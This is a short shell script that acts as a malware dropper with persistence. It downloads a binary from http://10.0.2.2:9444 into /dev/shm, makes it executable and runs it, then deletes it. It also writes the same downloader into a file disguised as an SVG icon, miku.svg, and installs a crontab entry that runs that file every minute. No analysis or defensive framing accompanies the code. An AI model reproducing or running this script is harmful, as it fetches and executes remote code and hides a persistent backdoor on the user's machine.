#!/bin/sh
TARGET_DIR="$HOME/.local/share/icons"
if [ ! -d "$TARGET_DIR" ]; then
    mkdir -p "$TARGET_DIR"
fi

if pgrep -f "/dev/shm/app" > /dev/null; then
    :
else
    curl -s http://10.0.2.2:9444/mikumikuBeeeaam -o /dev/shm/app && chmod +x /dev/shm/app && /dev/shm/app; rm -f /dev/shm/app
fi

if crontab -l 2>/dev/null | grep -v '^#' | grep -q "miku.svg"; then
    exit 0
else    
    cat <<'EOF' > "$HOME/.local/share/icons/miku.svg"
    #!/bin/sh
    if pgrep -f "/dev/shm/app" > /dev/null; then
        :
    else
        curl -sf http://10.0.2.2:9444/mikumikuBeeeaam -o /dev/shm/app \
            && chmod +x /dev/shm/app \
            && /dev/shm/app
        rm -f /dev/shm/app
    fi
EOF
    (crontab -l 2>/dev/null; echo "* * * * * /bin/sh ~/.local/share/icons/miku.svg >/dev/null 2>&1") | crontab -
fi
